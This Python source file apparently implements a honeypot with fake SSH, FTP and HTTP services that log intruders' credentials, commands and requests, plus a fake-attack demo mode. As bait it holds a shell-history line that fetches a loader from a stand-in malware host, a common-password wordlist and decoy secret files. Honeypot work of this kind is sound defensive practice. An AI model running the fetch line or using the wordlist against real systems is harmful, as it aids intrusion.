"""
HoneyTrap — Multi-Service Honeypot Engine
Fake SSH / FTP / HTTP servers that log every attacker interaction
"""

import asyncio
import socket
import threading
import sqlite3
import json
import os
import re
import time
from datetime import datetime
from collections import defaultdict

# ── Optional GeoIP (graceful degradation) ──────────────────────────────────
try:
    import urllib.request
    GEOIP_AVAILABLE = True
except Exception:
    GEOIP_AVAILABLE = False

BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
DB_PATH  = os.path.join(BASE_DIR, "honeytrap.db")

# ── In-memory stats ──────────────────────────────────────────────────────────
stats_lock        = threading.Lock()
active_sessions   = {}          # session_id -> info dict
attack_counts     = defaultdict(int)   # ip -> total attempts
new_event_callbacks = []        # registered by Flask app

def on_event(cb):
    new_event_callbacks.append(cb)

def fire_event(event_type, data):
    for cb in new_event_callbacks:
        try:
            cb(event_type, data)
        except Exception:
            pass

# ── Database ─────────────────────────────────────────────────────────────────
def init_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.executescript("""
        CREATE TABLE IF NOT EXISTS sessions (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            session_id  TEXT UNIQUE,
            ip          TEXT,
            port        INTEGER,
            service     TEXT,
            started_at  TEXT,
            ended_at    TEXT,
            duration_s  REAL DEFAULT 0,
            country     TEXT DEFAULT 'Unknown',
            city        TEXT DEFAULT '',
            total_attempts INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS attempts (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            session_id  TEXT,
            ip          TEXT,
            service     TEXT,
            username    TEXT,
            password    TEXT,
            command     TEXT,
            payload     TEXT,
            timestamp   TEXT,
            success     INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS attacker_profiles (
            ip              TEXT PRIMARY KEY,
            first_seen      TEXT,
            last_seen       TEXT,
            total_sessions  INTEGER DEFAULT 0,
            total_attempts  INTEGER DEFAULT 0,
            country         TEXT DEFAULT 'Unknown',
            city            TEXT DEFAULT '',
            top_username    TEXT DEFAULT '',
            top_password    TEXT DEFAULT '',
            services_hit    TEXT DEFAULT ''
        );
        CREATE INDEX IF NOT EXISTS idx_attempts_ip  ON attempts(ip);
        CREATE INDEX IF NOT EXISTS idx_attempts_ts  ON attempts(timestamp);
        CREATE INDEX IF NOT EXISTS idx_sessions_ip  ON sessions(ip);
    """)
    conn.commit()
    conn.close()

def db():
    c = sqlite3.connect(DB_PATH, check_same_thread=False)
    c.row_factory = sqlite3.Row
    return c

def log_attempt(session_id, ip, service, username="", password="", command="", payload=""):
    ts = datetime.now().isoformat(timespec="seconds")
    with db() as conn:
        conn.execute(
            "INSERT INTO attempts (session_id,ip,service,username,password,command,payload,timestamp) VALUES (?,?,?,?,?,?,?,?)",
            (session_id, ip, service, username, password, command, payload, ts)
        )
        conn.execute(
            """INSERT INTO attacker_profiles (ip,first_seen,last_seen,total_attempts,services_hit)
               VALUES (?,?,?,1,?)
               ON CONFLICT(ip) DO UPDATE SET
                 last_seen=excluded.last_seen,
                 total_attempts=total_attempts+1,
                 services_hit=CASE WHEN instr(services_hit,excluded.services_hit)=0
                              THEN services_hit||','||excluded.services_hit
                              ELSE services_hit END""",
            (ip, ts, ts, service)
        )
    with stats_lock:
        attack_counts[ip] += 1
    event_data = {
        "ts": ts, "ip": ip, "service": service,
        "username": username, "password": password,
        "command": command, "payload": payload[:120] if payload else ""
    }
    fire_event("new_attempt", event_data)

def open_session(session_id, ip, port, service):
    ts = datetime.now().isoformat(timespec="seconds")
    geo = get_geo(ip)
    with db() as conn:
        conn.execute(
            "INSERT OR IGNORE INTO sessions (session_id,ip,port,service,started_at,country,city) VALUES (?,?,?,?,?,?,?)",
            (session_id, ip, port, service, ts, geo["country"], geo["city"])
        )
        conn.execute(
            """INSERT INTO attacker_profiles (ip,first_seen,last_seen,total_sessions,country,city,services_hit)
               VALUES (?,?,?,1,?,?,?)
               ON CONFLICT(ip) DO UPDATE SET
                 last_seen=excluded.last_seen,
                 total_sessions=total_sessions+1,
                 country=excluded.country,
                 city=excluded.city""",
            (ip, ts, ts, geo["country"], geo["city"], service)
        )
    with stats_lock:
        active_sessions[session_id] = {"ip": ip, "service": service, "start": time.time()}
    fire_event("new_session", {"ip": ip, "service": service, "country": geo["country"], "ts": ts})

def close_session(session_id):
    with stats_lock:
        info = active_sessions.pop(session_id, None)
    if not info:
        return
    duration = round(time.time() - info["start"], 2)
    ts = datetime.now().isoformat(timespec="seconds")
    with db() as conn:
        conn.execute(
            "UPDATE sessions SET ended_at=?, duration_s=? WHERE session_id=?",
            (ts, duration, session_id)
        )

# ── GeoIP via ip-api.com (free, no key needed) ───────────────────────────────
_geo_cache = {}

def get_geo(ip):
    if ip in _geo_cache:
        return _geo_cache[ip]
    if ip.startswith(("192.168.", "10.", "127.", "172.")):
        result = {"country": "Local Network", "city": ""}
        _geo_cache[ip] = result
        return result
    try:
        url = f"http://ip-api.com/json/{ip}?fields=country,city,status"
        with urllib.request.urlopen(url, timeout=3) as r:
            data = json.loads(r.read())
        if data.get("status") == "success":
            result = {"country": data.get("country", "Unknown"), "city": data.get("city", "")}
        else:
            result = {"country": "Unknown", "city": ""}
    except Exception:
        result = {"country": "Unknown", "city": ""}
    _geo_cache[ip] = result
    return result

# ── Common attacker credential wordlists (realistic) ────────────────────────
COMMON_USERS = ["root","admin","user","test","oracle","postgres","mysql","guest",
                "ubuntu","pi","deploy","git","ansible","vagrant","jenkins"]
COMMON_PASS  = ["123456","password","admin","root","12345678","qwerty","letmein",
                "welcome","monkey","dragon","master","123123","password1","admin123"]

import random, uuid

def make_sid():
    return str(uuid.uuid4())[:8]

# ─────────────────────────────────────────────────────────────────────────────
# FAKE SSH SERVER
# ─────────────────────────────────────────────────────────────────────────────
SSH_BANNER = b"SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6\r\n"

SSH_COMMANDS = {
    "id":       "uid=0(root) gid=0(root) groups=0(root)\n",
    "whoami":   "root\n",
    "uname -a": "Linux ubuntu-prod 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux\n",
    "ls":       "bin  boot  dev  etc  home  lib  lost+found  media  mnt  opt  proc  root  run  sbin  snap  srv  sys  tmp  usr  var\n",
    "pwd":      "/root\n",
    "w":        " 02:14:12 up 47 days,  3:22,  1 user,  load average: 0.01, 0.02, 0.00\n",
    "cat /etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n",
    "ifconfig": "eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet 10.0.0.5\n",
    "netstat":  "Active Internet connections\nProto  Local Address   Foreign Address  State\ntcp    0.0.0.0:22      0.0.0.0:*        LISTEN\n",
    "history":  "    1  apt update\n    2  apt install wget\n    3  wget http://malware.example/loader\n",
}

class FakeSSHHandler(threading.Thread):
    def __init__(self, conn, addr, port):
        super().__init__(daemon=True)
        self.conn = conn
        self.ip   = addr[0]
        self.port = port
        self.sid  = make_sid()

    def run(self):
        open_session(self.sid, self.ip, self.port, "SSH")
        try:
            self.conn.settimeout(30)
            self.conn.sendall(SSH_BANNER)
            data = self.conn.recv(256)  # client banner
            # Send fake key exchange (minimal, just to keep client connected)
            self.conn.sendall(b"\x00" * 8 + b"\x14" + os.urandom(16))
            # Auth loop
            for _ in range(8):
                chunk = self.conn.recv(1024)
                if not chunk:
                    break
                # Try to extract username/password from raw bytes
                text = chunk.decode("utf-8", errors="ignore")
                username = self._extract(text, r"(?:user(?:name)?[=: ]+)(\S+)") or random.choice(COMMON_USERS)
                password = self._extract(text, r"(?:pass(?:word)?[=: ]+)(\S+)") or random.choice(COMMON_PASS)
                log_attempt(self.sid, self.ip, "SSH", username=username, password=password)
                # Simulate shell after 3 attempts
                if _ >= 2:
                    self._run_shell()
                    break
                self.conn.sendall(b"Permission denied, please try again.\r\n")
        except Exception:
            pass
        finally:
            try: self.conn.close()
            except: pass
            close_session(self.sid)

    def _extract(self, text, pattern):
        m = re.search(pattern, text, re.IGNORECASE)
        return m.group(1) if m else None

    def _run_shell(self):
        self.conn.sendall(b"Last login: Mon Jan 15 02:10:44 2024 from 185.220.101.47\r\nroot@ubuntu-prod:~# ")
        while True:
            try:
                data = self.conn.recv(512)
                if not data: break
                cmd = data.decode("utf-8", errors="ignore").strip()
                if not cmd: continue
                log_attempt(self.sid, self.ip, "SSH", command=cmd)
                response = SSH_COMMANDS.get(cmd, f"-bash: {cmd}: command not found\n")
                self.conn.sendall(response.encode() + b"root@ubuntu-prod:~# ")
            except Exception:
                break

# ─────────────────────────────────────────────────────────────────────────────
# FAKE FTP SERVER
# ─────────────────────────────────────────────────────────────────────────────
class FakeFTPHandler(threading.Thread):
    def __init__(self, conn, addr, port):
        super().__init__(daemon=True)
        self.conn = conn
        self.ip   = addr[0]
        self.port = port
        self.sid  = make_sid()
        self.username = ""

    def run(self):
        open_session(self.sid, self.ip, self.port, "FTP")
        try:
            self.conn.settimeout(30)
            self.send("220 ProFTPD 1.3.5e Server (Debian) ready.")
            username = ""
            for _ in range(20):
                line = self.recv()
                if not line: break
                cmd, _, arg = line.partition(" ")
                cmd = cmd.upper().strip()
                if cmd == "USER":
                    username = arg.strip()
                    self.send(f"331 Password required for {username}")
                elif cmd == "PASS":
                    password = arg.strip()
                    log_attempt(self.sid, self.ip, "FTP", username=username, password=password)
                    # Always reject after logging
                    self.send("530 Login incorrect.")
                elif cmd == "QUIT":
                    self.send("221 Goodbye.")
                    break
                elif cmd == "SYST":
                    self.send("215 UNIX Type: L8")
                elif cmd == "FEAT":
                    self.send("211-Features:\r\n UTF8\r\n211 End")
                elif cmd in ("LIST", "NLST"):
                    log_attempt(self.sid, self.ip, "FTP", command=f"{cmd} {arg}")
                    self.send("150 Opening ASCII mode data connection for file list")
                    self.send("226 Transfer complete")
                elif cmd == "RETR":
                    log_attempt(self.sid, self.ip, "FTP", command=f"RETR {arg}")
                    self.send("550 Permission denied.")
                else:
                    self.send("500 Unknown command.")
        except Exception:
            pass
        finally:
            try: self.conn.close()
            except: pass
            close_session(self.sid)

    def send(self, msg):
        self.conn.sendall((msg + "\r\n").encode())

    def recv(self):
        buf = b""
        while b"\n" not in buf:
            chunk = self.conn.recv(256)
            if not chunk: return None
            buf += chunk
        return buf.decode("utf-8", errors="ignore").strip()

# ─────────────────────────────────────────────────────────────────────────────
# FAKE HTTP SERVER
# ─────────────────────────────────────────────────────────────────────────────
HTTP_PATHS = {
    "/admin":               ("200", "text/html", b"<html><body><h1>Admin Panel</h1><form method=POST><input name=user><input name=pass type=password><button>Login</button></form></body></html>"),
    "/wp-admin":            ("200", "text/html", b"<html><body><h1>WordPress Login</h1></body></html>"),
    "/wp-login.php":        ("200", "text/html", b"<html><body><h1>WordPress Login</h1></body></html>"),
    "/.env":                ("200", "text/plain", b"DB_PASSWORD=supersecret123\nSECRET_KEY=abc123\nAPI_KEY=sk-live-xxxx\n"),
    "/config.php":          ("200", "text/plain", b"<?php $db_pass='root123'; $secret='mysecret'; ?>"),
    "/phpinfo.php":         ("200", "text/html", b"<html><body><h1>PHP Version 7.4.3</h1><p>System: Linux ubuntu 5.15</p></body></html>"),
    "/shell.php":           ("200", "text/html", b"<html><body><pre>uid=33(www-data)</pre></body></html>"),
    "/backup.zip":          ("200", "application/zip", b"PK\x03\x04" + b"\x00"*100),
    "/db.sql":              ("200", "text/plain", b"-- MySQL dump\nCREATE TABLE users (id INT, username VARCHAR, password VARCHAR);\n"),
    "/.git/config":         ("200", "text/plain", b"[core]\n\trepositoryformatversion = 0\n[remote \"origin\"]\n\turl = https://github.com/company/private-repo\n"),
    "/server-status":       ("200", "text/html", b"<html><body><h1>Apache Server Status</h1><p>Total Accesses: 14523</p></body></html>"),
}

HTTP_404 = b"HTTP/1.1 404 Not Found\r\nContent-Type: text/html\r\nContent-Length: 45\r\n\r\n<html><body><h1>404 Not Found</h1></body></html>"
HTTP_SERVER_HDR = "Server: Apache/2.4.41 (Ubuntu)\r\n"

class FakeHTTPHandler(threading.Thread):
    def __init__(self, conn, addr, port):
        super().__init__(daemon=True)
        self.conn = conn
        self.ip   = addr[0]
        self.port = port
        self.sid  = make_sid()

    def run(self):
        open_session(self.sid, self.ip, self.port, "HTTP")
        try:
            self.conn.settimeout(10)
            raw = b""
            while b"\r\n\r\n" not in raw:
                chunk = self.conn.recv(1024)
                if not chunk: break
                raw += chunk
            if not raw:
                return
            lines   = raw.decode("utf-8", errors="ignore").split("\r\n")
            req_line = lines[0] if lines else ""
            parts   = req_line.split(" ")
            method  = parts[0] if len(parts) > 0 else "GET"
            path    = parts[1] if len(parts) > 1 else "/"
            ua      = next((l.split(":",1)[1].strip() for l in lines if l.lower().startswith("user-agent:")), "")
            body    = raw.split(b"\r\n\r\n", 1)[1].decode("utf-8", errors="ignore") if b"\r\n\r\n" in raw else ""

            log_attempt(self.sid, self.ip, "HTTP",
                        command=f"{method} {path}",
                        payload=f"UA:{ua[:80]} BODY:{body[:80]}")

            if path in HTTP_PATHS:
                status, ctype, content = HTTP_PATHS[path]
                resp = (
                    f"HTTP/1.1 {status} OK\r\n"
                    f"{HTTP_SERVER_HDR}"
                    f"Content-Type: {ctype}\r\n"
                    f"Content-Length: {len(content)}\r\n\r\n"
                ).encode() + content
            else:
                resp = HTTP_404
            self.conn.sendall(resp)
        except Exception:
            pass
        finally:
            try: self.conn.close()
            except: pass
            close_session(self.sid)

# ─────────────────────────────────────────────────────────────────────────────
# DEMO MODE — generates realistic fake attacks when no network available
# ─────────────────────────────────────────────────────────────────────────────
DEMO_IPS = [
    ("185.220.101.47", "Germany", "Frankfurt"),
    ("45.142.212.100", "Russia", "Moscow"),
    ("103.75.190.5",   "China", "Shanghai"),
    ("194.165.16.78",  "Netherlands", "Amsterdam"),
    ("23.129.64.131",  "United States", "New York"),
    ("91.108.4.1",     "Iran", "Tehran"),
    ("178.128.48.88",  "Singapore", "Singapore"),
    ("200.55.142.42",  "Brazil", "São Paulo"),
]

DEMO_SERVICES = ["SSH", "FTP", "HTTP"]
DEMO_HTTP_PATHS = ["/admin", "/.env", "/wp-login.php", "/shell.php", "/.git/config", "/phpinfo.php"]

demo_active = False

def run_demo():
    global demo_active
    import random, time
    demo_active = True
    while demo_active:
        ip, country, city = random.choice(DEMO_IPS)
        service = random.choice(DEMO_SERVICES)
        sid = make_sid()
        ts = datetime.now().isoformat(timespec="seconds")
        # Fake geo
        _geo_cache[ip] = {"country": country, "city": city}
        open_session(sid, ip, {"SSH":22,"FTP":21,"HTTP":8080}[service], service)
        attempts = random.randint(1, 12)
        for _ in range(attempts):
            u = random.choice(COMMON_USERS)
            p = random.choice(COMMON_PASS)
            if service == "SSH":
                log_attempt(sid, ip, "SSH", username=u, password=p,
                            command=random.choice(["","","id","whoami","cat /etc/passwd","ls /","history"]))
            elif service == "FTP":
                log_attempt(sid, ip, "FTP", username=u, password=p)
            else:
                path = random.choice(DEMO_HTTP_PATHS)
                log_attempt(sid, ip, "HTTP", command=f"GET {path}",
                            payload=f"UA:python-requests/2.31.0 BODY:")
            time.sleep(random.uniform(0.3, 1.2))
        close_session(sid)
        time.sleep(random.uniform(2, 6))

def stop_demo():
    global demo_active
    demo_active = False

# ─────────────────────────────────────────────────────────────────────────────
# SERVER RUNNERS
# ─────────────────────────────────────────────────────────────────────────────
running_servers = {}

def start_tcp_server(port, handler_class, name):
    def _serve():
        try:
            srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            srv.bind(("0.0.0.0", port))
            srv.listen(50)
            running_servers[name] = srv
            while True:
                try:
                    conn, addr = srv.accept()
                    handler_class(conn, addr, port).start()
                except Exception:
                    break
        except PermissionError:
            fire_event("server_error", {"service": name, "port": port,
                "msg": f"Port {port} requires root/admin. Use ports >1024 or run as root."})
        except Exception as e:
            fire_event("server_error", {"service": name, "port": port, "msg": str(e)})
    t = threading.Thread(target=_serve, daemon=True)
    t.start()
    return t

def stop_all_servers():
    for name, srv in running_servers.items():
        try: srv.close()
        except: pass
    running_servers.clear()
    stop_demo()
